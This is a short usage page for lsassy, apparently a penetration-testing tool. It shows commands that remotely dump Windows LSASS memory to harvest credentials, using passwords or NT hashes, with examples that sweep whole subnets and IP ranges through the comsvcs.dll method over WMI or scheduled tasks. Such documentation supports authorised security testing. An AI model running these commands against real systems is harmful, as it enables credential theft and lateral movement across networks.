# Basic Usage

**lsassy** works out of the box on multiple targets (IP(s), range(s), CIDR(s), hostname(s), FQDN(s), file(s) containing a list of targets)

```bash
lsassy [-d domain] -u user -p password targets
lsassy [-d domain] -u user -H [LM:]NT targets
```

By default, lsassy will try to dump lsass remotely using `comsvcs.dll` method, either via WMI or via a remote scheduled task.

## Examples

```bash
 lsassy -d adsec.local -u pixis -p p4ssw0rd 192.168.1.0/24
 lsassy -d adsec.local -u pixis -p p4ssw0rd 192.168.1.1-10
 lsassy -d adsec.local -u pixis -p p4ssw0rd hosts.txt
 lsassy -d adsec.local -u pixis -p p4ssw0rd 192.168.1.1-192.168.1.10
```